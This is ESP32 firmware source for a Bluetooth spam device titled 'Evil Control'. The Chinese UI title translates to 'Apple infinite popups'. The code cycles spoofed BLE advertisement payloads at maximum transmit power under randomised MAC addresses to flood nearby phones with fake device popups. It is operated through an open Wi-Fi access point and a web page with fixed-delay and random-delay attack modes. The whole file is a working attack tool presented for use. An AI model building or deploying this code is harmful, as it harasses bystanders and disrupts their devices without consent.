#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "esp_log.h"
#include "nvs_flash.h"
#include "esp_random.h"
#include "esp_wifi.h"
#include "esp_mac.h"
#include "esp_http_server.h"
#include "led_strip.h"

// 必须包含 esp_bt.h 以操作 Controller
#include "esp_bt.h"

// --- 兼容性宏定义 ---
#ifndef ESP_BLE_PWR_TYPE_ADV
#define ESP_BLE_PWR_TYPE_ADV 0 
#endif
#ifndef ESP_PWR_LVL_P9
#define ESP_PWR_LVL_P9 7
#endif
// -------------------

// NimBLE Stack
#include "host/ble_hs.h"
#include "host/util/util.h"
#include "services/gap/ble_svc_gap.h"
#include "nimble/nimble_port.h"
#include "nimble/nimble_port_freertos.h"

#include "devices.h"

static const char *TAG = "EVIL_CONTROL";

// ================= 配置区域 =================
#define WIFI_SSID      "Evil-Control"
#define WIFI_PASS      "" 
#define MAX_STA_CONN   4
#define LED_GPIO       48 

#define DEFAULT_DELAY  150
#define MIN_DELAY      20
#define MAX_DELAY      1000
// ===========================================

// 全局状态
static volatile bool is_attacking = false;
static volatile bool is_led_enabled = true; 
static volatile int  attack_delay_ms = DEFAULT_DELAY; // 固定模式的基准延时
static volatile bool is_random_mode = false;          // true=随机模式, false=固定模式

static led_strip_handle_t led_strip;

// --- LED 核心控制 ---
// 逻辑：关闭 -> 紫色(待机) -> 绿色(固定攻击) -> 蓝色(随机攻击)
void refresh_led_state(void) {
    if (!led_strip) return;

    if (!is_led_enabled) {
        led_strip_set_pixel(led_strip, 0, 0, 0, 0);
    } else {
        if (!is_attacking) {
            // 待机：紫色
            led_strip_set_pixel(led_strip, 0, 15, 0, 15);
        } else {
            if (is_random_mode) {
                // 随机攻击：蓝色 (新需求)
                led_strip_set_pixel(led_strip, 0, 0, 0, 25);
            } else {
                // 固定攻击：绿色
                led_strip_set_pixel(led_strip, 0, 0, 25, 0);
            }
        }
    }
    led_strip_refresh(led_strip);
}

void configure_led(void) {
    led_strip_config_t strip_config = {
        .strip_gpio_num = LED_GPIO,
        .max_leds = 1, 
    };
    led_strip_rmt_config_t rmt_config = {
        .resolution_hz = 10 * 1000 * 1000, 
        .flags.with_dma = false,
    };
    ESP_ERROR_CHECK(led_strip_new_rmt_device(&strip_config, &rmt_config, &led_strip));
    led_strip_clear(led_strip);
}

// --- BLE 核心逻辑 ---
void set_random_mac(void) {
    uint8_t addr[6];
    esp_fill_random(addr, 6);
    addr[0] |= 0xC0; 
    ble_hs_id_set_rnd(addr);
}

void perform_advertising_cycle(void) {
    struct ble_gap_adv_params adv_params;
    int device_type = esp_random() % 2;
    const uint8_t *payload_data;
    size_t payload_len;

    if (device_type == 0) {
        payload_data = DEVICES[esp_random() % DEVICES_COUNT];
        payload_len = 31;
    } else {
        payload_data = SHORT_DEVICES[esp_random() % SHORT_DEVICES_COUNT];
        payload_len = 23;
    }

    set_random_mac();
    ble_gap_adv_set_data(payload_data, payload_len);

    memset(&adv_params, 0, sizeof(adv_params));
    adv_params.conn_mode = BLE_GAP_CONN_MODE_NON;
    adv_params.disc_mode = BLE_GAP_DISC_MODE_GEN;
    adv_params.itvl_min = 32; 
    adv_params.itvl_max = 32;

    ble_gap_adv_start(BLE_OWN_ADDR_RANDOM, NULL, BLE_HS_FOREVER, &adv_params, NULL, NULL);
}

// --- HTTP 服务器 ---

const char *HTML_PAGE = 
"<!DOCTYPE html>"
"<html lang='en'>"
"<head>"
"<meta charset='UTF-8'>"
"<meta name='viewport' content='width=device-width, initial-scale=1.0, user-scalable=no'>"
"<title>Evil Controller</title>"
"<style>"
    "body { background-color: #121212; color: #ffffff; font-family: sans-serif; margin: 0; display: flex; flex-direction: column; align-items: center; justify-content: center; min-height: 100vh; position: relative; }"
    ".container { text-align: center; width: 90%; max-width: 400px; }"
    "h1 { font-weight: 300; letter-spacing: 2px; margin-bottom: 10px; color: #ccc; }"
    "#status-text { font-size: 14px; color: #666; margin-bottom: 30px; font-weight: bold; text-transform: uppercase; letter-spacing: 1px; }"
    ".btn { display: block; width: 100%; padding: 25px; margin: 15px 0; border: none; border-radius: 16px; font-size: 20px; font-weight: 600; cursor: pointer; transition: all 0.2s ease; box-shadow: 0 4px 15px rgba(0,0,0,0.3); -webkit-tap-highlight-color: transparent; }"
    ".btn:active { transform: scale(0.96); }"
    /* 颜色定义 */
    ".btn-fixed { background: linear-gradient(135deg, #00b09b, #96c93d); color: white; }" /* 绿色：固定 */
    ".btn-rnd { background: linear-gradient(135deg, #2980b9, #6dd5fa); color: white; }"   /* 蓝色：随机 */
    ".btn-off { background: linear-gradient(135deg, #8e44ad, #c0392b); color: white; }"   /* 紫红：停止 */
    ".btn-led { background: linear-gradient(135deg, #f39c12, #d35400); color: white; }"   /* 橙色：灯光 */
    
    ".indicator { height: 10px; width: 10px; background-color: #444; border-radius: 50%; display: inline-block; margin-right: 8px; }"
    
    /* 状态指示灯颜色 */
    ".active-fixed .indicator { background-color: #00ff00; box-shadow: 0 0 10px #00ff00; }"
    ".active-rnd .indicator { background-color: #00BFFF; box-shadow: 0 0 10px #00BFFF; }"
    ".standby .indicator { background-color: #9b59b6; box-shadow: 0 0 5px #9b59b6; }"

    ".slider-container { margin: 20px 0; padding: 15px; background: #1e1e1e; border-radius: 12px; }"
    ".slider-label { display: flex; justify-content: space-between; color: #ccc; font-size: 14px; margin-bottom: 10px; }"
    "input[type=range] { width: 100%; -webkit-appearance: none; background: transparent; }"
    "input[type=range]::-webkit-slider-thumb { -webkit-appearance: none; height: 20px; width: 20px; border-radius: 50%; background: #00b09b; margin-top: -8px; }"
    "input[type=range]::-webkit-slider-runnable-track { width: 100%; height: 4px; background: #444; }"

    /* 语言切换按钮 */
    ".lang-switch { position: absolute; top: 20px; right: 20px; background: #333; border: 1px solid #555; color: #fff; padding: 5px 10px; border-radius: 8px; cursor: pointer; font-size: 12px; }"
"</style>"
"</head>"
"<body>"
    "<button class='lang-switch' onclick='toggleLang()'>EN / 中文</button>"
    
    "<div class='container'>"
        "<h1 data-key='title'>EVIL CONTROL</h1>"
        "<div id='status-badge' class='standby'><span class='indicator'></span><span id='status-text' data-key='st_standby'>SYSTEM STANDBY</span></div>"
        
        "<div class='slider-container'>"
            "<div class='slider-label'><span data-key='slider_label'>FIXED DELAY (ms)</span><span id='delay-val'>150</span></div>"
            "<input type='range' id='delay-slider' min='20' max='1000' step='10' value='150' oninput='onSliderChange(this.value)' onchange='sendDelay(this.value)'>"
        "</div>"

        /* 按钮功能重组：点击直接激活对应模式 */
        "<button class='btn btn-fixed' onclick=\"sendCommand('start_fixed')\" data-key='btn_fixed'>START FIXED</button>"
        "<button class='btn btn-rnd' onclick=\"sendCommand('start_rnd')\" data-key='btn_rnd'>START RANDOM</button>"
        "<button class='btn btn-off' onclick=\"sendCommand('off')\" data-key='btn_stop'>STOP ALL</button>"
        "<button id='btn-led' class='btn btn-led' onclick=\"toggleLed()\" data-key='btn_led_on'>LIGHT: ON</button>"
    "</div>"

    "<script>"
        // 语言字典
        "const dict = {"
            "'title': {'en': 'EVIL CONTROL', 'zh': '苹果无限弹窗'},"
            "'st_standby': {'en': 'SYSTEM STANDBY', 'zh': '系统待机中'},"
            "'st_fixed': {'en': 'FIXED ATTACK ACTIVE', 'zh': '固定延时攻击中'},"
            "'st_rnd': {'en': 'RANDOM ATTACK ACTIVE', 'zh': '随机延时攻击中'},"
            "'slider_label': {'en': 'FIXED DELAY (ms)', 'zh': '固定延时周期 (毫秒)'},"
            "'btn_fixed': {'en': 'START FIXED', 'zh': '启用固定延时'},"
            "'btn_rnd': {'en': 'START RANDOM', 'zh': '启用随机延时'},"
            "'btn_stop': {'en': 'STOP ALL', 'zh': '停止所有攻击'},"
            "'btn_led_on': {'en': 'LIGHT: ON', 'zh': '灯光: 开'},"
            "'btn_led_off': {'en': 'LIGHT: OFF', 'zh': '灯光: 关'}"
        "};"
        
        "let curLang = 'en';" // 默认英文

        "function toggleLang() {"
            "curLang = (curLang === 'en') ? 'zh' : 'en';"
            "applyLang();"
        "}"

        "function applyLang() {"
            "document.querySelectorAll('[data-key]').forEach(el => {"
                "const key = el.getAttribute('data-key');"
                "if(dict[key]) el.innerText = dict[key][curLang];"
            "});"
            // 特殊处理 LED 按钮的状态文字
            "updateLedBtnText();" 
        "}"

        // UI 状态更新
        "function updateUI(active, rnd) {"
            "const text = document.getElementById('status-text');"
            "const badge = document.getElementById('status-badge');"
            
            "badge.className = '';" // 清除所有类
            
            "if(active) {"
                "if(rnd) {"
                    "badge.classList.add('active-rnd');"
                    "text.setAttribute('data-key', 'st_rnd');"
                "} else {"
                    "badge.classList.add('active-fixed');"
                    "text.setAttribute('data-key', 'st_fixed');"
                "}"
            "} else {"
                "badge.classList.add('standby');"
                "text.setAttribute('data-key', 'st_standby');"
            "}"
            "applyLang();" // 重新应用语言以更新状态文字
        "}"

        "let ledState = true;"
        "function updateLedBtn(is_on) {"
            "ledState = is_on;"
            "const btn = document.getElementById('btn-led');"
            "btn.style.opacity = is_on ? '1' : '0.5';"
            "updateLedBtnText();"
        "}"

        "function updateLedBtnText() {"
            "const btn = document.getElementById('btn-led');"
            "const key = ledState ? 'btn_led_on' : 'btn_led_off';"
            "btn.setAttribute('data-key', key);"
            "btn.innerText = dict[key][curLang];"
        "}"

        "function onSliderChange(val) {"
            "document.getElementById('delay-val').innerText = val;"
        "}"
        "function sendDelay(val) {"
            "fetch('/set_delay?val=' + val);"
        "}"
        "function sendCommand(cmd) {"
            "fetch('/' + cmd).then(res => res.json()).then(data => {"
                "updateUI(data.active === 1, data.rnd === 1);"
            "}).catch(e => alert('Connection Lost'));"
        "}"
        "function toggleLed() {"
            "fetch('/toggle_led').then(res => res.text()).then(state => {"
                "updateLedBtn(state === '1');"
            "});"
        "}"
        "window.onload = function() {"
            "fetch('/status').then(res => res.json()).then(data => {"
                "updateUI(data.active === 1, data.rnd === 1);"
                "updateLedBtn(data.led === 1);"
                "document.getElementById('delay-slider').value = data.delay;"
                "onSliderChange(data.delay);"
            "});"
        "};"
    "</script>"
"</body>"
"</html>";

esp_err_t root_handler(httpd_req_t *req) {
    httpd_resp_send(req, HTML_PAGE, HTTPD_RESP_USE_STRLEN);
    return ESP_OK;
}

// 状态查询接口
esp_err_t status_handler(httpd_req_t *req) {
    char resp[100];
    sprintf(resp, "{\"active\": %d, \"led\": %d, \"delay\": %d, \"rnd\": %d}", 
            is_attacking ? 1 : 0, 
            is_led_enabled ? 1 : 0,
            attack_delay_ms,
            is_random_mode ? 1 : 0);
    httpd_resp_send(req, resp, HTTPD_RESP_USE_STRLEN);
    return ESP_OK;
}

// 设置固定延时
esp_err_t delay_handler(httpd_req_t *req) {
    char buf[32];
    if (httpd_req_get_url_query_str(req, buf, sizeof(buf)) == ESP_OK) {
        char val_str[10];
        if (httpd_query_key_value(buf, "val", val_str, sizeof(val_str)) == ESP_OK) {
            int new_val = atoi(val_str);
            if (new_val < MIN_DELAY) new_val = MIN_DELAY;
            if (new_val > MAX_DELAY) new_val = MAX_DELAY;
            attack_delay_ms = new_val;
        }
    }
    httpd_resp_send(req, "OK", HTTPD_RESP_USE_STRLEN);
    return ESP_OK;
}

// 切换 LED
esp_err_t led_toggle_handler(httpd_req_t *req) {
    is_led_enabled = !is_led_enabled;
    refresh_led_state();
    const char *resp = is_led_enabled ? "1" : "0";
    httpd_resp_send(req, resp, HTTPD_RESP_USE_STRLEN);
    return ESP_OK;
}

// 启动固定模式
esp_err_t start_fixed_handler(httpd_req_t *req) {
    is_attacking = true;
    is_random_mode = false; // 关闭随机
    refresh_led_state(); // 更新为绿色
    // 返回JSON以便前端更新UI
    httpd_resp_send(req, "{\"active\": 1, \"rnd\": 0}", HTTPD_RESP_USE_STRLEN);
    return ESP_OK;
}

// 启动随机模式
esp_err_t start_rnd_handler(httpd_req_t *req) {
    is_attacking = true;
    is_random_mode = true; // 开启随机
    refresh_led_state(); // 更新为蓝色
    httpd_resp_send(req, "{\"active\": 1, \"rnd\": 1}", HTTPD_RESP_USE_STRLEN);
    return ESP_OK;
}

// 停止所有
esp_err_t off_handler(httpd_req_t *req) {
    is_attacking = false;
    // 随机模式状态保持不变或复位皆可，这里不影响，因为attacking为false了
    refresh_led_state(); // 更新为紫色
    httpd_resp_send(req, "{\"active\": 0, \"rnd\": 0}", HTTPD_RESP_USE_STRLEN);
    return ESP_OK;
}

void start_webserver(void) {
    httpd_config_t config = HTTPD_DEFAULT_CONFIG();
    config.max_uri_handlers = 10;
    config.lru_purge_enable = true; 
    httpd_handle_t server = NULL;

    if (httpd_start(&server, &config) == ESP_OK) {
        httpd_uri_t uri_root = { .uri = "/", .method = HTTP_GET, .handler = root_handler, .user_ctx = NULL };
        httpd_uri_t uri_status = { .uri = "/status", .method = HTTP_GET, .handler = status_handler, .user_ctx = NULL };
        httpd_uri_t uri_led = { .uri = "/toggle_led", .method = HTTP_GET, .handler = led_toggle_handler, .user_ctx = NULL };
        httpd_uri_t uri_delay = { .uri = "/set_delay", .method = HTTP_GET, .handler = delay_handler, .user_ctx = NULL };
        
        // 新的控制接口
        httpd_uri_t uri_fixed = { .uri = "/start_fixed", .method = HTTP_GET, .handler = start_fixed_handler, .user_ctx = NULL };
        httpd_uri_t uri_rnd = { .uri = "/start_rnd", .method = HTTP_GET, .handler = start_rnd_handler, .user_ctx = NULL };
        httpd_uri_t uri_off = { .uri = "/off", .method = HTTP_GET, .handler = off_handler, .user_ctx = NULL };

        httpd_register_uri_handler(server, &uri_root);
        httpd_register_uri_handler(server, &uri_status);
        httpd_register_uri_handler(server, &uri_led);
        httpd_register_uri_handler(server, &uri_delay);
        httpd_register_uri_handler(server, &uri_fixed);
        httpd_register_uri_handler(server, &uri_rnd);
        httpd_register_uri_handler(server, &uri_off);
        ESP_LOGI(TAG, "UI Server running on port 80");
    }
}

// --- Wi-Fi 初始化 ---
void wifi_init_softap(void) {
    esp_netif_init();
    esp_event_loop_create_default();
    esp_netif_create_default_wifi_ap();
    wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
    esp_wifi_init(&cfg);

    wifi_config_t wifi_config = {
        .ap = {
            .ssid = WIFI_SSID,
            .ssid_len = strlen(WIFI_SSID),
            .channel = 6, 
            .password = WIFI_PASS,
            .max_connection = MAX_STA_CONN,
            .authmode = WIFI_AUTH_OPEN,
        },
    };
    if (strlen(WIFI_PASS) > 0) wifi_config.ap.authmode = WIFI_AUTH_WPA_WPA2_PSK;

    esp_wifi_set_mode(WIFI_MODE_AP);
    esp_wifi_set_config(WIFI_IF_AP, &wifi_config);
    esp_wifi_start();
    ESP_LOGI(TAG, "AP Started: %s", WIFI_SSID);
}

// --- 核心任务 (逻辑更新) ---
void juice_task(void *param) {
    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, ESP_PWR_LVL_P9);

    while (1) {
        if (is_attacking) {
            ble_gap_adv_stop();
            perform_advertising_cycle();
            
            int wait_ms = 100;

            if (is_random_mode) {
                // 随机模式：20ms 到 1000ms 之间的随机数
                // 算法: random % (max - min + 1) + min
                wait_ms = (esp_random() % (MAX_DELAY - MIN_DELAY + 1)) + MIN_DELAY;
            } else {
                // 固定模式：使用全局变量
                wait_ms = attack_delay_ms;
            }

            vTaskDelay(pdMS_TO_TICKS(wait_ms));
        } else {
            if (ble_gap_adv_active()) {
                ble_gap_adv_stop();
            }
            vTaskDelay(pdMS_TO_TICKS(500));
        }
    }
}

// NimBLE 任务
void ble_host_task(void *param) {
    nimble_port_run();
    nimble_port_freertos_deinit();
}
void on_sync(void) {}

void app_main(void) {
    esp_err_t ret = nvs_flash_init();
    if (ret == ESP_ERR_NVS_NO_FREE_PAGES || ret == ESP_ERR_NVS_NEW_VERSION_FOUND) {
        ESP_ERROR_CHECK(nvs_flash_erase());
        nvs_flash_init();
    }

    configure_led();
    refresh_led_state(); // 初始状态

    wifi_init_softap();
    start_webserver();

    nimble_port_init();
    ble_hs_cfg.sync_cb = on_sync;
    nimble_port_freertos_init(ble_host_task);
    
    xTaskCreate(juice_task, "juice", 4096, NULL, 5, NULL);
}